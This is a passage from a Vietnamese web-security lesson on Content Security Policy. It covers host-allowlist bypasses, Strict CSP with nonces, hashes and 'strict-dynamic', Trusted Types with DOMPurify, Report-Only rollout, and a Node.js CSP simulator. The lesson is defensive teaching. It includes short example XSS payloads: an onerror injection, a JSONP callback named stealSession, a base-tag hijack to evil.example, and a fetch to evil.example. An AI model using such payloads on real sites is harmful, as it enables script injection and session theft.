<div class="pitfall co-tieu-de"><p><strong>Bẫy — Thêm <code>'unsafe-inline'</code> (hoặc <code>'unsafe-eval'</code>) để tắt lỗi đỏ trong Console, hoặc quên nháy đơn quanh <code>'self'</code>.</strong> Ngay khoảnh khắc bạn viết <code>script-src 'self' 'unsafe-inline'</code> mà không có nonce hay hash, bất kỳ kẻ xấu nào chèn được <code>&lt;script&gt;...&lt;/script&gt;</code> hay <code>&lt;img src=x onerror="..."&gt;</code> đều chạy JavaScript tự do — coi như CSP mất sạch tác dụng chống XSS! Tương tự, <code>'unsafe-eval'</code> mở khoá <code>eval()</code>, <code>new Function()</code> và <code>setTimeout("...")</code> dạng chuỗi, mở lại lối vào DOM XSS. Tuyệt đối không để <code>'unsafe-inline'</code> đứng một mình hay <code>'unsafe-eval'</code> trong <code>script-src</code> ở môi trường thật.</p></div>

<h3>2. Vì sao CSP danh sách tên miền thất bại — và Strict CSP dùng Nonce, Hash và 'strict-dynamic'</h3>
<p>Khi mới làm quen CSP, gần như ai cũng viết kiểu <strong>host allowlist</strong> (danh sách trắng tên miền) như sau:</p>
<p><code>script-src 'self' https://cdn.jsdelivr.net https://ajax.googleapis.com https://www.googletagmanager.com</code></p>
<p><strong>Nếu kẻ xấu tìm ra lỗ XSS trên trang dùng chính sách này thì sao?</strong> Hắn không chạy được <code>&lt;script&gt;alert(1)&lt;/script&gt;</code> nội tuyến, nên trông có vẻ an toàn — cho tới khi bạn để ý thứ gì đang nằm sẵn trên các tên miền được cho phép đó:</p>
<ul>
  <li><strong>Endpoint JSONP (JSON with Padding):</strong> nhiều API bên thứ ba và endpoint cũ nhận tham số <code>?callback=</code> rồi phản chiếu thẳng tên hàm do người gọi gửi vào trong phản hồi JavaScript hợp lệ xuất phát từ chính tên miền <em>được cho phép</em> (ví dụ <code>&lt;script src="https://allowed-cdn.example/jsonp?callback=stealSession"&gt;</code>).</li>
  <li><strong>Script gadget (mảnh mã sẵn có bị lợi dụng) trên CDN công cộng:</strong> một <em>script gadget</em> là đoạn mã hợp lệ nằm sẵn trong thư viện trên trang, vốn đọc các thuộc tính HTML bình thường (như <code>ng-app</code> hay <code>ng-click</code> trong AngularJS 1.x) rồi thực thi biểu thức JavaScript từ đó. Vì các CDN lớn như <code>cdnjs</code>, <code>jsdelivr</code> hay <code>googleapis</code> lưu hàng loạt phiên bản thư viện cũ chứa gadget như vậy, kẻ xấu chỉ cần chèn thuộc tính HTML thường là chạy được JavaScript tuỳ ý mà không cần một thẻ <code>&lt;script&gt;</code> nội tuyến nào.</li>
  <li><strong>Chính tên miền <code>'self'</code> của bạn:</strong> nhớ rằng một <strong>origin</strong> (nguồn) là bộ ba chính xác <code>scheme + host + port</code> (ví dụ <code>https://labflow.local:443</code>). Nếu trang của bạn cho người dùng tải tệp lên và phục vụ lại trên cùng origin đó, hoặc có một endpoint JSONP nội bộ, thì ngay cả <code>'self'</code> cũng bị lợi dụng để vượt CSP.</li>
</ul>
<p>Trong bài nghiên cứu nổi tiếng tại hội nghị ACM CCS 2016 (<em>"CSP Is Dead, Long Live CSP!"</em> của Lukas Weichselbaum và các cộng sự tại Google), nhóm tác giả đã khảo sát các cấu hình CSP triển khai thực tế trên web và chỉ ra rằng phần lớn chính sách chỉ dựa vào danh sách tên miền đều có thể bị vượt qua bằng JSONP hoặc gadget trên CDN được tin cậy. Từ đó ra đời chuẩn hiện đại được Google, OWASP và W3C khuyến nghị: <strong>Strict CSP</strong> (CSP chặt) dựa trên <strong>nonce</strong> hoặc <strong>hash</strong> mật mã kết hợp <code>'strict-dynamic'</code>.</p>

<p><img src="https://media.cuongthai.com/images/courses/web-security/sec-2-4-csp-a1.webp" alt="Minh hoạ cơ chế Strict CSP dùng Nonce: máy chủ tạo một dấu khoá duy nhất mới cho mỗi phản hồi và đóng lên các thẻ script hợp lệ để chúng đi qua cổng kiểm duyệt của trình duyệt, trong khi mọi script kẻ xấu chèn vào không có dấu khớp đều bị chặn lại."></p>
<p><em>Hình trên:</em> cách Strict CSP dùng Nonce hoạt động. Với mỗi phản hồi HTTP, máy chủ đúc một mã nonce mật mã mới duy nhất rồi đóng lên cả header <code>Content-Security-Policy</code> lẫn từng thẻ <code>&lt;script nonce="..."&gt;</code> hợp lệ. Bất kỳ thẻ script nào kẻ xấu chèn vào đều không có con dấu khớp nên bị chặn ngay tại cổng trình duyệt.</p>

<h4>Cách A: Strict CSP dùng Nonce (tốt nhất cho ứng dụng dựng trang động SSR như Express, Next.js động, Spring Boot)</h4>
<p><strong>Nonce</strong> (viết tắt của <em>"number used once"</em> — số chỉ dùng một lần) là một chuỗi ngẫu nhiên không thể đoán trước, được máy chủ sinh mới cho <strong>từng phản hồi HTTP</strong> bằng bộ sinh số ngẫu nhiên an toàn mật mã (tối thiểu <strong>128 bit / 16 byte</strong> mã hoá Base64, ví dụ <code>crypto.randomBytes(16).toString('base64')</code>). Hãy theo dõi vòng đời 4 bước của nó:</p>

<div class="lz-flow">
  <div class="lz-step"><span class="lz-k">Bước 1</span><span class="lz-t">Sinh nonce 128-bit mới</span><span class="lz-d">Middleware của Express/Next.js/Spring tạo một chuỗi Base64 ngẫu nhiên hoàn toàn mới cho mỗi request HTML đi tới (không dùng <code>Math.random()</code>, không dùng lại).</span></div>
  <div class="lz-step"><span class="lz-k">Bước 2</span><span class="lz-t">Gắn vào header CSP</span><span class="lz-d">Máy chủ đặt <code>Content-Security-Policy: script-src 'nonce-abc123...' 'strict-dynamic'; object-src 'none'; base-uri 'none'</code>.</span></div>
  <div class="lz-step"><span class="lz-k">Bước 3</span><span class="lz-t">Đóng dấu thẻ script hợp lệ</span><span class="lz-d">Template HTML chỉ gắn <code>nonce="abc123..."</code> vào các thẻ <code>&lt;script&gt;</code> của chính ứng dụng — tuyệt đối không gắn vào dữ liệu người dùng nhập.</span></div>
  <div class="lz-step"><span class="lz-k">Bước 4</span><span class="lz-t">Trình duyệt đối chiếu trước khi chạy</span><span class="lz-d">Trình duyệt chạy các script có đúng nonce (cùng script con do chúng tạo ra nhờ <code>'strict-dynamic'</code>). Mọi <code>&lt;script&gt;</code> hay <code>onerror=</code> kẻ xấu chèn đều không đoán được nonce và bị chặn đứng.</span></div>
</div>

<p><strong>Điểm tinh tế cần biết về <code>'unsafe-inline'</code> đi kèm nonce:</strong> trên trình duyệt hỗ trợ CSP Level 2 trở lên, chỉ cần <code>script-src</code> có một <code>'nonce-...'</code> hoặc <code>'sha256-...'</code> hợp lệ là trình duyệt sẽ <strong>tự động bỏ qua</strong> <code>'unsafe-inline'</code>. Vì vậy đôi khi bạn thấy công thức Strict CSP tương thích trình duyệt cổ của Google viết <code>script-src 'nonce-...' 'strict-dynamic' https: 'unsafe-inline'</code>: trình duyệt CSP3 hiện đại bỏ qua cả <code>https:</code> lẫn <code>'unsafe-inline'</code> (chỉ thực thi nonce và <code>'strict-dynamic'</code>), còn trình duyệt rất cũ không bị hỏng giao diện. Với ứng dụng web hiện đại không cần hỗ trợ trình duyệt cổ, bỏ hẳn <code>'unsafe-inline'</code> giúp header gọn sạch và dễ kiểm tự động trong CI hơn.</p>

<h4>Cách B: Strict CSP dùng Hash (tốt nhất cho trang HTML tĩnh, SSG, hoặc trang lưu cache trên CDN/nginx)</h4>
<p><strong>Nếu trang của bạn được dựng tĩnh lúc build (Next.js SSG, Astro, trang tài liệu) và lưu cache trên Cloudflare hay nginx cho hàng nghìn người cùng xem thì sao?</strong> Bạn <em>không thể</em> nhét nonce động vào tệp HTML đã cache — vì mọi người dùng đều nhận đúng một chuỗi nonce giống hệt nhau, kẻ xấu chỉ cần tự mở trang đọc nonce rồi nhét vào payload Stored XSS!</p>
<p>Với trang tĩnh, hãy dùng <strong>hash</strong> (mã băm): tính giá trị băm SHA-256 (hoặc SHA-384 / SHA-512) của <strong>chính xác từng byte UTF-8</strong> nằm giữa thẻ <code>&lt;script&gt;...&lt;/script&gt;</code>, mã hoá Base64 rồi đặt <code>'sha256-&lt;base64&gt;'</code> vào <code>script-src</code>. Chỉ cần thêm đúng một dấu cách hay ký tự xuống dòng là mã băm đổi hoàn toàn, nên script bị sửa hay chèn thêm sẽ rớt kiểm tra ngay lập tức. (Lưu ý: thuộc tính sự kiện nội tuyến như <code>&lt;button onclick="save()"&gt;</code> không chạy được chỉ với hash trừ khi bật thêm <code>'unsafe-hashes'</code> — cách sạch và an toàn nhất luôn là bỏ <code>onclick=</code> và gắn sự kiện bằng <code>addEventListener</code> trong file script.)</p>
<p><strong>CSP và Subresource Integrity (SRI) bổ sung cho nhau ra sao:</strong> nonce/hash trong CSP cấp phép <em>script nào</em> được phép chạy, còn <strong>SRI</strong> (<code>&lt;script src="https://cdn.example/lib.js" integrity="sha384-..." crossorigin="anonymous"&gt;</code>) kiểm tra toàn vẹn xem nội dung tệp script tải từ CDN bên thứ ba có bị sửa lén hay không. Riêng CSP không phát hiện được khi một tệp script vốn đã tin cậy bị chỉnh sửa nội dung trên máy chủ gốc — vì vậy trên trang nhạy cảm (như thanh toán hay đăng nhập), hãy luôn kết hợp CSP với SRI hoặc tự host và kiểm soát chặt tệp script.</p>

<h4><code>'strict-dynamic'</code> giải quyết bài toán script bên thứ ba ra sao — và bất ngờ số 1 hay làm vỡ app</h4>
<p>Ứng dụng thực tế thường nạp các script tin cậy (thống kê truy cập, cổng thanh toán, khung chat) và các script này lại tự tạo thêm thẻ <code>&lt;script&gt;</code> con bằng <code>document.createElement('script')</code>. Nếu không có <code>'strict-dynamic'</code>, các script con đó không mang nonce nên bị chặn, buộc bạn phải liệt kê cả tá tên miền CDN. Thêm <code>'strict-dynamic'</code> báo cho trình duyệt CSP Level 3 phân biệt rõ hai cách một script xuất hiện trên trang:</p>
<ul>
  <li><strong>Script do trình phân tích HTML chèn (<em>parser-inserted</em> — bắt buộc có nonce hoặc hash):</strong> thẻ <code>&lt;script src="/static/app.js" nonce="..."&gt;</code> nằm sẵn trong mã HTML gốc gửi từ server và được HTML parser của trình duyệt đọc trực tiếp.</li>
  <li><strong>Script tạo động bằng DOM API (<em>non-parser-inserted</em> — được thừa hưởng tin cậy):</strong> thẻ script được tạo lúc chạy bằng JavaScript như <code>const s = document.createElement('script'); s.src = '...'; document.head.appendChild(s);</code> do một script <em>đã được xác thực</em> bằng nonce hoặc hash gọi — dưới <code>'strict-dynamic'</code>, nó tự động thừa hưởng quyền tin cậy mà không cần tự mang nonce hay nằm trong danh sách tên miền.</li>
</ul>
<p><strong>Bất ngờ số 1 hay làm sập web lúc mới bật:</strong> một khi đã có <code>'strict-dynamic'</code> trong <code>script-src</code>, trình duyệt hiện đại sẽ <strong>bỏ qua danh sách tên miền LẪN <code>'self'</code></strong>! Ngay cả thẻ <code>&lt;script src="/static/app.js"&gt;</code> của chính bạn cũng bị <strong>chặn</strong> nếu thẻ đó không gắn kèm <code>nonce="..."</code> (hoặc không được nạp động bởi một script đã có nonce). Bạn sẽ nhìn thấy tận mắt hiện tượng này trong Demo 2 ngay bên dưới.</p>

<table>
  <thead>
    <tr>
      <th>Chiến lược CSP</th>
      <th>Cách tin cậy script</th>
      <th>Dùng được với cache HTML trên CDN / trang tĩnh?</th>
      <th>Khả năng chống vượt bằng JSONP / gadget CDN</th>
    </tr>
  </thead>
  <tbody>
    <tr>
      <td><strong>Host Allowlist</strong> (<code>script-src 'self' https://cdn...</code>)</td>
      <td>Theo tên miền / nguồn URL</td>
      <td>Có</td>
      <td><strong>Yếu</strong> — chỉ cần một endpoint JSONP hoặc thư viện cũ trên tên miền được phép là vượt qua</td>
    </tr>
    <tr>
      <td><strong>Strict CSP dùng Nonce</strong> (<code>'nonce-...' 'strict-dynamic'</code>)</td>
      <td>Chuỗi ngẫu nhiên 128-bit riêng cho từng phản hồi HTTP</td>
      <td><strong>Không</strong> — HTML phải dựng động theo từng request (<code>Cache-Control: no-store</code> / private)</td>
      <td><strong>Mạnh</strong> — bỏ qua hoàn toàn tên miền lạ và thẻ bị chèn</td>
    </tr>
    <tr>
      <td><strong>Strict CSP dùng Hash</strong> (<code>'sha256-...' 'strict-dynamic'</code>)</td>
      <td>Mã băm mật mã khớp chính xác từng byte nội dung script</td>
      <td><strong>Có</strong> — lý tưởng cho SSG, trang tài liệu và tệp tĩnh chạy trên nginx</td>
      <td><strong>Mạnh</strong> — cần bước build tự cập nhật header khi nội dung script thay đổi</td>
    </tr>
  </tbody>
</table>

<div class="pitfall co-tieu-de"><p><strong>Bẫy — Dùng lại/cache nonce, quên <code>base-uri 'none'</code>, hoặc quên gắn <code>nonce</code> cho script của chính mình khi bật <code>'strict-dynamic'</code>.</strong> Ba lỗi kinh điển với Strict CSP: (1) sinh nonce một lần lúc khởi động server hoặc để nginx/Cloudflare lưu cache trang HTML chứa nonce khiến nonce đoán được và mất tác dụng; (2) đặt <code>default-src 'self'; script-src 'nonce-...' 'strict-dynamic'</code> mà THIẾU <code>base-uri 'none'</code> cho phép kẻ xấu chèn <code>&lt;base href=&quot;https://evil.example/&quot;&gt;</code>, bẻ lái chính thẻ <code>&lt;script src="/app.js" nonce="..."&gt;</code> của bạn (vốn VẪN mang nonce đúng!) sang tải <code>https://evil.example/app.js</code>; (3) bật <code>'strict-dynamic'</code> nhưng quên gắn <code>nonce</code> lên thẻ <code>&lt;script src="/static/..."&gt;</code> của chính mình khiến toàn bộ bundle bị trình duyệt chặn.</p></div>

<h3>3. Trusted Types + CSP: khoá luôn các "hố nguy hiểm" của DOM XSS</h3>
<p>Ở <a href="/courses/web-security/learn?lessonSlug=sec-2-1-cac-loai">Bài 2.1</a> và <a href="/courses/web-security/learn?lessonSlug=sec-2-3-sanitize">Bài 2.3</a>, chúng ta đã hẹn quay lại với <strong>Trusted Types</strong> (Kiểu Tin cậy). Vì sao đã có Strict CSP mà vẫn cần Trusted Types? Strict CSP chặn thẻ <code>&lt;script&gt;</code> bị chèn và thuộc tính <code>onerror</code> — nhưng nó không ngăn được chính đoạn JavaScript <em>đã có nonce hợp lệ</em> của bạn vô tình ghi chuỗi thô từ người dùng vào các "hố nguy hiểm" (DOM sink) như <code>element.innerHTML</code>, <code>document.write()</code> hay <code>script.src</code> (ví dụ nạp URL độc hoặc chèn form lừa đảo HTML vào trang).</p>
<p>Khi thêm hai chỉ thị Trusted Types vào header CSP, trình duyệt sẽ từ chối mọi chuỗi JavaScript thường gán vào các hố DOM nguy hiểm và ném lỗi <code>TypeError</code> ngay lập tức, trừ khi giá trị đó đi qua một chính sách đã đăng ký rõ ràng. Khi kết hợp Trusted Types với DOMPurify, hãy <strong>chọn MỘT trong hai cách sau</strong> (và nhớ đặt tên policy trong header <code>trusted-types</code> khớp đúng với cách bạn chọn):</p>
<ul>
  <li><strong>Cách 1 — Tự bọc policy riêng (như đoạn mã bên dưới):</strong> khai báo <code>require-trusted-types-for 'script'; trusted-types dompurify-policy dompurify;</code> trong header CSP, đăng ký <code>window.trustedTypes.createPolicy('dompurify-policy', ...)</code> và truyền <code>{ RETURN_TRUSTED_TYPE: false }</code> bên trong <code>createHTML</code> để DOMPurify trả về chuỗi đã làm sạch rồi policy của bạn tự đóng gói thành đối tượng <code>TrustedHTML</code>. (Vẫn phải giữ <code>dompurify</code> trong danh sách: bên trong, DOMPurify phân tích đầu vào bằng <code>DOMParser</code> — bản thân nó cũng là một sink của Trusted Types — qua policy tích hợp tên <code>dompurify</code>; thiếu tên này thì khi bật chế độ cưỡng chế, việc làm sạch hỏng.)</li>
  <li><strong>Cách 2 — Dùng thẳng policy tích hợp của DOMPurify (gọn hơn, không cần tự gọi <code>createPolicy</code>):</strong> header CSP <strong>bắt buộc phải</strong> khai báo <code>require-trusted-types-for 'script'; trusted-types dompurify;</code> (tên policy cố định mà DOMPurify tự đăng ký). Khi đó bạn gọi thẳng <code>container.innerHTML = DOMPurify.sanitize(dirtyHtml, { RETURN_TRUSTED_TYPE: true })</code> để nhận luôn <code>TrustedHTML</code>.</li>
</ul>

<pre><code class="language-javascript"><span class="tok-comment">// Minh hoạ trên trình duyệt: Cách 1 (tự bọc policy riêng 'dompurify-policy')</span>
<span class="tok-comment">// Header bắt buộc: require-trusted-types-for 'script'; trusted-types dompurify-policy dompurify;</span>
<span class="tok-comment">// (đoạn này không chạy trong bài Node; nối tiếp phần làm sạch HTML ở Bài 2.3)</span>
import DOMPurify from 'dompurify';

let htmlPolicy = null;
if (typeof window !== 'undefined' &amp;&amp; window.trustedTypes) {
  htmlPolicy = window.trustedTypes.createPolicy('dompurify-policy', {
    <span class="tok-comment">// RETURN_TRUSTED_TYPE: false trả về chuỗi đã làm sạch để policy tự bọc thành TrustedHTML</span>
    createHTML: (dirty) =&gt; DOMPurify.sanitize(dirty, { RETURN_TRUSTED_TYPE: false }),
  });
}

export function renderRichHtml(container, dirtyHtml) {
  if (htmlPolicy) {
    <span class="tok-comment">// Trả về đối tượng TrustedHTML được innerHTML chấp nhận khi bật require-trusted-types-for 'script'</span>
    container.innerHTML = htmlPolicy.createHTML(dirtyHtml);
  } else {
    <span class="tok-comment">// Dự phòng cho trình duyệt chưa hỗ trợ gốc Trusted Types</span>
    container.innerHTML = DOMPurify.sanitize(dirtyHtml);
  }
}

<span class="tok-comment">// Hoặc Cách 2 (header khi đó PHẢI đổi thành: trusted-types dompurify;):</span>
<span class="tok-comment">// container.innerHTML = DOMPurify.sanitize(dirtyHtml, { RETURN_TRUSTED_TYPE: true });</span>

<span class="tok-comment">// Mọi chỗ lỡ gán chuỗi thô ở bất kỳ đâu trong codebase đều nổ TypeError ngay lập tức:</span>
<span class="tok-comment">// container.innerHTML = userBio; // -&gt; TypeError: This document requires 'TrustedHTML' assignment.</span></code></pre>

<p><em>Ghi chú trung thực về hỗ trợ trình duyệt:</em> Trusted Types đã được hỗ trợ ổn định nhiều năm trên nhóm trình duyệt nhân Chromium (Chrome, Edge) và là chuẩn W3C đang mở rộng dần sang các trình duyệt khác. Hãy luôn kiểm tra khả năng hỗ trợ (<code>if (window.trustedTypes)</code>) và giữ lớp DOMPurify / thoát ký tự ở bên dưới — Trusted Types đóng vai trò rào chắn bổ sung biến lỗi DOM XSS âm thầm thành lỗi runtime nổ rõ ràng ngay từ lúc code và test.</p>

<h3>4. Chế độ Report-Only và chiến lược triển khai dần không làm sập web</h3>
<p><strong>Nếu bạn bật thẳng một header <code>Content-Security-Policy</code> chặt lên đồ án SWP391 hay web chạy thật trên VPS mà không thử nghiệm trước thì sao?</strong> Trang chủ trông có vẻ ổn — cho tới khi người dùng nhắn báo nút thanh toán bấm không ăn, Google Fonts biến mất, ảnh đại diện trên Cloudflare R2 trắng xoá, hoặc script hydrate của Next.js bị trình duyệt âm thầm chặn mất!</p>
<p>Đó là lý do CSP cung cấp sẵn chế độ chạy nháp không chặn: <strong><code>Content-Security-Policy-Report-Only</code></strong> (Chính sách chỉ báo cáo). Khi nhận header này, trình duyệt vẫn chấm điểm mọi tài nguyên theo đúng luật mới, in cảnh báo đỏ trong DevTools Console và gửi POST một báo cáo JSON vi phạm về máy chủ thu thập của bạn — <strong>nhưng KHÔNG chặn bất kỳ tài nguyên nào của người dùng thật</strong>.</p>
<p>Hay hơn nữa: máy chủ có thể gửi <strong>CÙNG LÚC</strong> cả hai header trong giai đoạn nâng cấp — giữ chính sách nền đang chạy ổn trong <code>Content-Security-Policy</code> (đang chặn thật), đồng thời thử nghiệm chính sách chặt hơn trong <code>Content-Security-Policy-Report-Only</code> (đang theo dõi)!</p>

<h4>Hai định dạng gửi báo cáo vi phạm: <code>report-uri</code> và <code>report-to</code> + <code>Reporting-Endpoints</code></h4>
<ul>
  <li><strong><code>report-uri /api/csp-report</code> (CSP Level 2 — chuẩn cũ, vẫn rất phổ biến):</strong> được đánh dấu lỗi thời (deprecated) ở CSP Level 3 nhưng vẫn được hầu hết trình duyệt hỗ trợ. Trình duyệt gửi POST với <code>Content-Type: application/csp-report</code> và phần thân JSON dạng <code>{ "csp-report": { "document-uri", "effective-directive", "blocked-uri", "disposition", ... } }</code>.</li>
  <li><strong><code>report-to csp-endpoint</code> + <code>Reporting-Endpoints: csp-endpoint="https://yourapp.com/api/csp-report"</code> (Reporting API v1 / CSP Level 3 — chuẩn hiện đại):</strong> gửi mảng JSON gom nhóm với <code>Content-Type: application/reports+json</code> dạng <code>[{ "type": "csp-violation", "url", "body": { "effectiveDirective", "blockedURL", "disposition", "sample" } }]</code>. (Lưu ý: header mới <code>Reporting-Endpoints</code> thay thế cho header <code>Report-To</code> dạng JSON cũ.)</li>
  <li><strong>Từ khoá <code>'report-sample'</code>:</strong> thêm <code>'report-sample'</code> vào <code>script-src</code> bảo trình duyệt đính kèm tối đa 40 ký tự đầu tiên của đoạn script/handler nội tuyến bị chặn vào báo cáo, giúp bạn phân biệt ngay trong tích tắc đâu là nút bấm cũ của app (<code>bookRoom(301)</code>) và đâu là payload XSS thật (<code>fetch("https://evil.example/...")</code>).</li>
</ul>

<p><strong>Kinh nghiệm thực tế:</strong> hãy đặt <strong>cả hai</strong> <code>report-uri /api/csp-report</code> và <code>report-to csp-endpoint</code> (kèm header <code>Reporting-Endpoints</code>) để phủ đủ mọi trình duyệt, đồng thời <strong>tăng cứng chính endpoint thu thập báo cáo</strong>: giới hạn kích thước thân request (vd 8–16 KB), giới hạn tần suất (rate limit) theo IP, che bớt tham số nhạy cảm như <code>?token=...</code> trong <code>document-uri</code> trước khi ghi log (xem <a href="/courses/web-security/learn?lessonSlug=sec-9-1-log">Bài 9.1</a>), và lọc bỏ nhiễu từ tiện ích mở rộng trình duyệt (<code>chrome-extension://</code>, <code>moz-extension://</code>, <code>safari-extension://</code>) vốn thuộc máy người dùng chứ không phải lỗi web của bạn.</p>

<p><img src="https://media.cuongthai.com/images/courses/web-security/sec-2-4-csp-a2.webp" alt="Sơ đồ hai giai đoạn triển khai dần Content Security Policy: Giai đoạn 1 bật chế độ Report-Only để quan sát lưu lượng và gom báo cáo vi phạm mà không làm gián đoạn người dùng, Giai đoạn 2 chuyển sang chế độ Enforce để chặn hẳn kịch bản độc và phát cảnh báo."></p>
<p><em>Hình trên:</em> mô hình triển khai hai nhịp an toàn. Nhịp 1 bật <code>Report-Only</code> để quan sát lưu lượng thật và gom báo cáo mà không làm gián đoạn người dùng, trong lúc đội dev lọc nhiễu extension và sửa dần các chỗ hợp lệ của app. Khi số lỗi thật của app về 0, chuyển sang nhịp 2 bật <code>Content-Security-Policy</code> (Enforce) để chặn hẳn mã độc và bắn cảnh báo.</p>

<h4>Lộ trình 5 giai đoạn triển khai dần CSP cho ứng dụng đang chạy</h4>
<div class="lz-flow">
  <div class="lz-step"><span class="lz-k">Giai đoạn 1</span><span class="lz-t">Kiểm kê &amp; gỡ mã nội tuyến</span><span class="lz-d">Liệt kê toàn bộ script, CSS, phông chữ, tên miền media (vd R2/S3) và API đang gọi. Chuyển <code>onclick="..."</code> sang <code>addEventListener</code> và loại bỏ <code>eval()</code>.</span></div>
  <div class="lz-step"><span class="lz-k">Giai đoạn 2</span><span class="lz-t">Bật Report-Only + điểm thu báo cáo</span><span class="lz-d">Đưa chính sách mục tiêu lên <code>Content-Security-Policy-Report-Only</code> kèm <code>/api/csp-report</code>. Chạy ở staging rồi production khoảng 1–2 tuần.</span></div>
  <div class="lz-step"><span class="lz-k">Giai đoạn 3</span><span class="lz-t">Phân loại nhiễu và sửa lỗi thật</span><span class="lz-d">Lọc bỏ báo cáo từ extension trình duyệt (<code>chrome-extension://</code>), sửa các vi phạm hợp lệ còn sót của app, và cân nhắc kéo API bên thứ ba về qua proxy backend.</span></div>
  <div class="lz-step"><span class="lz-k">Giai đoạn 4</span><span class="lz-t">Bật Enforce nền + siết dần</span><span class="lz-d">Đưa chính sách nền đã sạch (tối thiểu <code>object-src 'none'</code>, <code>base-uri 'none'</code>, <code>frame-ancestors 'none'</code>) sang <code>Content-Security-Policy</code> chặn thật, rồi chạy song song Strict Nonce/Hash ở <code>Report-Only</code> trước khi bật hẳn.</span></div>
  <div class="lz-step"><span class="lz-k">Giai đoạn 5</span><span class="lz-t">Giám sát đột biến &amp; khoá trong CI</span><span class="lz-d">Đặt cảnh báo khi báo cáo vi phạm tăng vọt (dấu hiệu sớm của đợt tấn công XSS hoặc bản deploy lỗi) và viết test CI chặn PR nào lỡ thêm <code>'unsafe-inline'</code> hay xoá <code>base-uri</code>.</span></div>
</div>

<div class="pitfall co-tieu-de"><p><strong>Bẫy — Cấu hình CSP ở CẢ nginx lẫn Express/Next.js, hoặc dính bẫy kế thừa <code>add_header</code> của nginx.</strong> Hai lỗi VPS rất hay gặp khi tự vận hành: (1) nếu nginx gửi <code>Content-Security-Policy: script-src 'self'</code> tĩnh MÀ Express lại gửi CSP nonce động, trình duyệt sẽ lấy <strong>phần giao</strong> của hai header — chặn sạch mọi script động hay script có nonce mà header tĩnh của nginx không cho phép! Hãy chọn <strong>đúng một nơi</strong> làm chủ CSP cho từng tuyến (Express/Next.js lo trang động có nonce; nginx lo trang tĩnh). (2) Trong nginx, chỉ cần bạn đặt <em>bất kỳ</em> dòng <code>add_header</code> nào bên trong khối <code>location { ... }</code> (như <code>Cache-Control</code>), nginx sẽ âm thầm <strong>xoá sạch</strong> mọi <code>add_header</code> kế thừa từ khối <code>server { ... }</code> cha — làm header CSP biến mất không báo lỗi! Luôn kiểm lại bằng <code>curl -I</code> trên từng đường dẫn.</p></div>

<h3>5. Chạy thử từng bước trên máy bạn (Node.js thuần, không cần cài gói npm)</h3>
<p>Đã đến lúc tự tay chạy và nhìn thấy tận mắt từng luật của CSP hoạt động. Chúng ta sẽ chạy bốn script Node.js tự đủ (Node 22+, không cần <code>npm install</code>) trong thư mục <code>chay/sec-2-4-csp/</code>. Giải thích nhanh 2 cú pháp JS có sẵn dùng trong script:</p>
<ul>
  <li><code>import crypto from 'node:crypto'</code> nạp thư viện mật mã có sẵn của Node: <code>crypto.randomBytes(16).toString('base64')</code> sinh 16 byte ngẫu nhiên an toàn mật mã (128 bit) dạng Base64, còn <code>crypto.createHash('sha256').update(str, 'utf8').digest('base64')</code> tính mã băm SHA-256.</li>
  <li><code>new Map()</code> lưu cặp khoá–giá trị (tên chỉ thị → danh sách nguồn) mà không lo đụng thuộc tính prototype, còn <code>export function ...</code> giúp các script và tệp test phía sau nhập lại hàm gọn gàng.</li>
</ul>

<h4>Demo 1: Nhìn tận mắt 4 cấu hình CSP yếu hoặc thiếu bị vượt qua</h4>
<p>Chạy lệnh <code>node chay/sec-2-4-csp/01-lo-hong-csp-yeu-va-bo-qua.mjs</code>. Lưu ý <code>evaluateCsp()</code> là <strong>bộ mô phỏng giảng dạy</strong> chứ không phải trình duyệt thật (xem tệp đầy đủ trong <code>chay/sec-2-4-csp/01-lo-hong-csp-yeu-va-bo-qua.mjs</code>), mô hình hoá các quy tắc cốt lõi của trình duyệt — gồm quy tắc chỉ thị trùng tên chỉ giữ bản đầu tiên, <code>default-src</code> KHÔNG bao phủ <code>base-uri</code>, và <code>'strict-dynamic'</code> bỏ qua danh sách tên miền lẫn <code>'self'</code>:</p>

<pre><code class="language-javascript"><span class="tok-comment">// chay/sec-2-4-csp/01-lo-hong-csp-yeu-va-bo-qua.mjs (bộ mô phỏng học tập — xem tệp đầy đủ trong chay/)</span>
<span class="tok-comment">// Chạy: node chay/sec-2-4-csp/01-lo-hong-csp-yeu-va-bo-qua.mjs</span>

export function parseCsp(headerValue) {
  const directives = new Map();
  if (!headerValue) return directives;
  for (const part of headerValue.split(';')) {
    const tokens = part.trim().split(/&#92;s+/).filter(Boolean);
    if (tokens.length === 0) continue;
    const name = tokens[0].toLowerCase();
    <span class="tok-comment">// Theo chuẩn CSP: nếu một chỉ thị lặp 2 lần, trình duyệt chỉ giữ bản ĐẦU TIÊN</span>
    if (!directives.has(name)) directives.set(name, tokens.slice(1));
  }
  return directives;
}

export function evaluateCsp(headerValue, event) {
  if (!headerValue) return { allowed: true, reason: 'No CSP header present' };
  const csp = parseCsp(headerValue);

  <span class="tok-comment">// Kiểm tra thẻ &lt;base href="..."&gt; (default-src KHÔNG bao phủ base-uri!)</span>
  if (event.kind === 'base-tag') {
    const baseUri = csp.get('base-uri');
    if (!baseUri) return { allowed: true, reason: 'base-uri omitted (default-src does NOT cover base-uri)' };
    if (baseUri.includes("'none'")) return { allowed: false, reason: "Blocked by base-uri 'none'" };
    if (baseUri.includes("'self'") &amp;&amp; event.origin === event.pageOrigin) {
      return { allowed: true, reason: "Matches base-uri 'self'" };
    }
    return { allowed: false, reason: &#96;Blocked by base-uri &#36;{baseUri.join(' ')}&#96; };
  }

  <span class="tok-comment">// (Nhánh kiểm tra connect-src rút gọn ở đây; xem tệp đầy đủ trong chay/sec-2-4-csp/)</span>
  const scriptSrc = csp.get('script-src') ?? csp.get('default-src');
  if (!scriptSrc) return { allowed: true, reason: 'Neither script-src nor default-src set' };

  const hasStrictDynamic = scriptSrc.includes("'strict-dynamic'");
  const hasNonceOrHash = scriptSrc.some(
    (s) =&gt; s.startsWith("'nonce-") || s.startsWith("'sha256-") || s.startsWith("'sha384-") || s.startsWith("'sha512-")
  );

  <span class="tok-comment">// 1. Inline script hoặc inline event handler (&lt;img onerror=...&gt;)</span>
  if (event.kind === 'inline-script' || event.kind === 'inline-handler') {
    if (event.kind === 'inline-script' &amp;&amp; event.nonce &amp;&amp; scriptSrc.includes(&#96;'nonce-&#36;{event.nonce}'&#96;)) {
      return { allowed: true, reason: &#96;Matches 'nonce-&#36;{event.nonce}'&#96; };
    }
    if (event.kind === 'inline-script' &amp;&amp; event.hash &amp;&amp; scriptSrc.includes(&#96;'&#36;{event.hash}'&#96;)) {
      return { allowed: true, reason: &#96;Matches '&#36;{event.hash}'&#96; };
    }
